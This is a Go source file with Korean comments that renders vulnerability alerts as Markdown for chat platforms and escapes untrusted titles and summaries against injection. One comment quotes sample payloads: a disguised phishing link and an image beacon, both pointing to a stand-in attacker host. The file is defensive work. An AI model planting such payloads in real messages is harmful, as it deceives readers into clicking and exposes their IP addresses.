package notify

import (
	"fmt"
	"strings"
)

// 이 파일은 'Markdown 계열' 채널(DingTalk, WeCom)에서 공용하는 메시지 렌더링입니다.
// Feishu는 카드 JSON, Telegram은 HTML, 이메일은 HTML을 사용하며 각각 어댑터에서 렌더링합니다.

// maxAssetsShown은 메시지에 최대 몇 개의 자산을 나열할지입니다. 하나의 취약점이 수십 개 자산에 앵커될 수 있습니다,
// 전부 나열하면 메시지가 과도하게 길어지고 정보 가치가 없다 — 4번째 이후 도메인은 아무도 IM에서 보지 않는다.
const maxAssetsShown = 3

// maxSummaryRunes는 요약이 몇 글자로 압축되는지를 나타냅니다. IM 메시지는 '자세히 보도록 안내'하는 것이며,
// 보고서 본문이 아니며, 전체 내용은 플랫폼에 있습니다.
const maxSummaryRunes = 120

// markdownReservedBytes는 메시지 헤더(요약 줄 + 레벨 분포 + 가능한 잘림 안내)를 위해 예약됩니다
// 및 꼬리(플랫폼 링크). 전체를 하나로 패키징할 때 이 부분을 예산에서 빼서 앞뒤가 잘리지 않도록 보장합니다—
// 머리와 꼬리가 잘리면 독자는 「이게 어느 배치인지, 몇 개가 아직 표시되지 않았는지」조차 알 수 없습니다.
const markdownReservedBytes = 320

// markdownEscape는 markdown 메타 문자를 이스케이프합니다.
//
// 왜 반드시 해야 하는가: 취약점 제목, 요약, 유형, 자산 표시 이름이 모두 **신뢰할 수 없는 출처**에서 옵니다—
// 제목과 요약은 모델 출력(모델이 읽는 피검 대상 응답)에서, 자산의 url은 스캔에서 나옵니다
// 얻은 전체 URL(대상이 제어할 수 있는 쿼리 문자열 포함). 이스케이프하지 않으면, 제목이
//
//	로그인 지점 SQL 인젝션 [긴급: 여기를 클릭해 계정 확인](http://attacker.tld)
//
// 의 취약점은 보안 엔지니어의 DingTalk/Feishu에서 **클릭 가능한 외부 링크**로 렌더링되며; 그리고
// `![](http://attacker.tld/beacon)`는 렌더링될 때 클라이언트가 가져가므로 알린 셈입니다
// 「이 취약점은 이미 확인됨」으로 표시하고 읽은 사람의 IP를 노출합니다. 악의 없는 내용이라도 주입된 굵은 글씨나
// 인용 블록도 아래의 심각한 취약점을 접기 선 밖으로 밀어낼 수 있습니다.
//
// 이스케이프 집합은 제목/링크/강조/목록/인용/취소선 등 구조를 바꾸거나 클릭 가능한 요소를 만들 수 있는 유형을 포함합니다
// 요소의 문자입니다. `\`를 가장 먼저 처리해야 하며, 그렇지 않으면 뒤에 보충된 역슬래시를 다시 이스케이프합니다.
func markdownEscape(s string) string {
	replacer := strings.NewReplacer(
		`\`, `\\`,
		"`", "\\`",
		"*", `\*`,
		"_", `\_`,
		"[", `\[`,
		"]", `\]`,
		"(", `\(`,
		")", `\)`,
		"!", `\!`,
		"#", `\#`,
		">", `\>`,
		"|", `\|`,
		"~", `\~`,
	)
	return replacer.Replace(s)
}

// markdownText는 신뢰할 수 없는 텍스트를 한 줄로 압축하고 이스케이프해 markdown 본문에 사용합니다.
// 단일 행화는 이스케이프 외의 나머지 절반이다: 줄바꿈 자체만으로 새 목록 항목이나 인용 블록을 위조할 수 있다,
// 하지만 이스케이프 문자로는 막을 수 없습니다.
func markdownText(s string, maxRunes int) string {
	return markdownEscape(OneLine(s, maxRunes))
}

// markdownTitle은 메시지 제목(IM 플랫폼의 제목 표시줄/카드 제목)을 반환하며, 내용은 **이스케이프되지 않은 원문**입니다.
//
// 여기서는 의도적으로 이스케이프하지 않는다. 이 제목은 네 가지 컨텍스트의 렌더러가 공유한다 — markdown 본문, Telegram의
// HTML, Feishu 카드의 plain_text, 그리고 범용 Webhook의 JSON 및 이메일 제목. 각 맥락의
// 이스케이프 규칙이 모두 다름(markdown 이스케이프를 HTML에 넣으면 보이는 백슬래시가 남고, JSON에 넣으면 오염됨
// 데이터), 따라서 이스케이프는 각 출력 측에서 담당해야 합니다. writeItem / feishuItemLines / 참고
// telegramEscape. 예전에 공유 함수에 markdown 이스케이프를 추가했더니 Telegram 메시지에서
// `\(1\)`처럼 보이는 역슬래시가 나타났습니다.
func markdownTitle(m Message) string {
	if m.Batch {
		return fmt.Sprintf("취약점 요약 · 총 %d건", len(m.Items))
	}
	if len(m.Items) == 0 {
		return "취약점 알림"
	}
	it := m.Items[0]
	return fmt.Sprintf("[%s] %s", SeverityLabel(it.Severity), OneLine(it.Title(), 0))
}

// markdownBody는 메시지 본문을 렌더링하고, 본문과 **실제로 기록된 항목 수**를 반환합니다.
//
// 반환값 kept는 이번 전달에서 실제로 도달한 항목 수이며, 호출자는 이를 기준으로 앞의 kept개 항목만 표시한다.
// 전달 완료 — 채널 길이 상한에 걸려 제외된 항목은 다음 배치로 남겨야 하며, 함께
// 성공으로 표시한다. 이것이 바로 '조용한 유실'의 원인이다. 메시지는 잘렸지만 전달 기록에는 모두 도달한 것으로 표시된다,
// 어디에서도 뒷부분이 전혀 전송되지 않았음을 알 수 없음.
//
// maxBytes<=0은 제한 없음을 의미.
func markdownBody(m Message, maxBytes int) (string, int) {
	if !m.Batch {
		if len(m.Items) == 0 {
			return "", 0
		}
		var b strings.Builder
		writeItem(&b, m.Items[0], "", true)
		// 단일 메시지는 초장문이어도 그대로 전송(최종 절단으로 보완): 취약점 하나의 부분 정보
		// 하나도 보내지 않는 것보다 낫습니다.
		return TruncateBytes(b.String(), maxBytes), 1
	}

	footer := ""
	if m.HomeURL != "" {
		footer = fmt.Sprintf("\n[플랫폼에서 전체 보기](%s)\n", m.HomeURL)
	}
	kept := packItemCount(m.Items, maxBytes, markdownReservedBytes, footer, byteSize, func(it Item, idx int) string {
		var b strings.Builder
		writeItem(&b, it, fmt.Sprintf("%d. ", idx+1), false)
		return b.String()
	})

	items := m.Items[:kept]
	var b strings.Builder
	b.WriteString(markdownBatchIntro(m, items, len(m.Items)))
	for i, it := range items {
		writeItem(&b, it, fmt.Sprintf("%d. ", i+1), false)
	}
	b.WriteString(footer)
	return TruncateBytes(b.String(), maxBytes), kept
}

// markdownBatchIntro는 요약 메시지의 서두를 렌더링합니다: 시간 범위, 건수, 등급 분포.
// 이것들이 있으면 요약을 받은 사람은 플랫폼에 들어가지 않고도 이 묶음이 즉시 처리해야 하는지 판단할 수 있다.
//
// items는 **실제로 담긴** 항목이고, total은 이번 배치의 예상 총수임. 둘이 다르면 반드시 명시
// 「몇 개가 다음 메시지에 있는지」——그렇지 않으면 독자는 메시지 헤더의 숫자가 전부라고 여길 것입니다,
// 반면 뒤쪽의 한 번도 전송되지 않은 항목들은 UI에 아예 존재하지 않습니다.
func markdownBatchIntro(m Message, items []Item, total int) string {
	var b strings.Builder
	if m.WindowMinutes > 0 {
		fmt.Fprintf(&b, "**최근 %d분간 취약점 %d개 신규 추가**", m.WindowMinutes, total)
	} else {
		fmt.Fprintf(&b, "**%d개의 취약점 추가됨**", total)
	}
	if extra := total - len(items); extra > 0 {
		fmt.Fprintf(&b, "(이 메시지에는 처음 %d개가 표시되며, 나머지 %d개는 다음 메시지에서 이어집니다)", len(items), extra)
	}
	// 등급별 분포를 제시하여 독자가 심각한 항목 유무를 한눈에 볼 수 있게 합니다. **이 항목에 실제로 포함된** 것만 집계합니다
	// 항목, '심각도 3'과 아래에서 셀 수 있는 항목이 일치하도록 보장한다.
	counts := map[string]int{}
	for _, it := range items {
		counts[it.Severity]++
	}
	var parts []string
	for _, sev := range []string{"critical", "high", "medium", "low"} {
		if n := counts[sev]; n > 0 {
			parts = append(parts, fmt.Sprintf("%s %d", SeverityLabel(sev), n))
		}
	}
	if len(parts) > 0 {
		b.WriteString("\n" + strings.Join(parts, " · "))
	}
	b.WriteString("\n\n")
	return b.String()
}

// writeItem은 단일 취약점 항목을 렌더링한다.
//
// prefix는 요약 목록의 일련번호에 사용되며, single=true이면 전체 버전(요약과 역링크 포함)을 렌더링합니다,
// 요약 목록에는 한 줄 요약만 렌더링하세요—그렇지 않으면 50개의 요약이 긴 문서 하나로 변합니다.
//
// 외부에서 온 모든 콘텐츠(제목/유형/자산/요약)는 markdownText를 거친다:
// 단일 행화 + 이스케이프. 백링크는 관리자가 설정한 public_base_url로 만들어지며, 신뢰할 수 없는 콘텐츠가 아닙니다,
// 그리고 클릭 가능한 링크여야 하므로 그대로 출력합니다.
func writeItem(b *strings.Builder, it Item, prefix string, single bool) {
	line := fmt.Sprintf("%s**%s · %s**", prefix, SeverityLabel(it.Severity), markdownText(it.Title(), 0))
	if !single {
		// 요약 모드: 한 줄로 표시하며, 자산과 요약은 압축되어 뒤에 이어집니다.
		var extras []string
		if a := assetLine(it.Assets, maxAssetsShown); a != "" {
			extras = append(extras, markdownText(a, 0))
		}
		if it.Summary != "" {
			extras = append(extras, markdownText(it.Summary, 60))
		}
		if len(extras) > 0 {
			line += " — " + strings.Join(extras, " · ")
		}
		b.WriteString(line + "\n")
		return
	}
	b.WriteString(line + "\n")
	if it.IsStatusChange() {
		fmt.Fprintf(b, "**상태 변경**: %s → %s\n",
			markdownText(StatusLabel(it.FromStatus), 0), markdownText(StatusLabel(it.ToStatus), 0))
	}
	if it.VulnClass != "" && it.VulnClass != it.Title() {
		fmt.Fprintf(b, "**유형**: %s\n", markdownText(it.VulnClass, 0))
	}
	if a := assetLine(it.Assets, maxAssetsShown); a != "" {
		fmt.Fprintf(b, "**자산**: %s\n", markdownText(a, 0))
	}
	if it.Summary != "" {
		if s := markdownText(it.Summary, maxSummaryRunes); s != "" {
			fmt.Fprintf(b, "**요약**: %s\n", s)
		}
	}
	if it.DetailURL != "" {
		fmt.Fprintf(b, "[상세 보기](%s)\n", it.DetailURL)
	}
}
